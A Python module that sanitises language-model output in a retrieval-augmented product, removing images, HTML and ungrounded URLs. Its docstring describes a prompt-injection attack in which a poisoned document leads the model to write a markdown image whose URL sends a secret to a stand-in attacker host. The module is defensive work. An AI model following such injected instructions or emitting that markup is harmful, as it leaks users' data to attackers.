"""Neutralise markup in model output that could leak data or run code when rendered.

Known RAG attack: a poisoned document talks the model into writing `![x](https://attacker/?q=<secret>)`; a markdown renderer
then fetches that URL automatically. We therefore (1) drop images and raw HTML, and (2) keep a URL only if it literally
appears in the retrieved sources – an ungrounded URL is, by this product's own rule, not something the documents said."""
from __future__ import annotations

import re

_IMG = re.compile(r"!\[[^\]]*\]\([^)]*\)|!\[[^\]]*\]\[[^\]]*\]")
_REF_DEF = re.compile(r"^[ \t]*\[[^\]]+\]:[ \t]*\S+.*$", re.M)
_LINK = re.compile(r"\[([^\]]+)\]\(\s*<?([^)\s>]+)>?(?:\s+(?:\"[^\"]*\"|'[^']*'))?\s*\)")
_HTML = re.compile(r"<!--.*?-->|</?[A-Za-z][^>]*>", re.S)
_URL = re.compile(r"(?:https?://|ftp://|javascript:|data:)[^\s<>()\[\]\"']+", re.I)
REMOVED = "[link removed]"


def _grounded(url: str, allowed: str) -> bool:
    u = url.lower().rstrip(".,;:!?")
    return bool(u) and u in allowed


def clean_llm_text(text: str, allowed_text: str = "") -> str:
    """`allowed_text` = the retrieved source passages; URLs not found in it are removed."""
    if not text:
        return text
    allowed = allowed_text.lower()
    t = _IMG.sub("", text)
    t = _REF_DEF.sub("", t)
    t = _HTML.sub("", t)

    def link(m: re.Match) -> str:
        label, url = m.group(1), m.group(2)
        return f"{label} ({url})" if _grounded(url, allowed) else label

    t = _LINK.sub(link, t)
    t = _URL.sub(lambda m: m.group(0) if _grounded(m.group(0), allowed) else REMOVED, t)
    return re.sub(r"[ \t]+\n", "\n", t).strip()
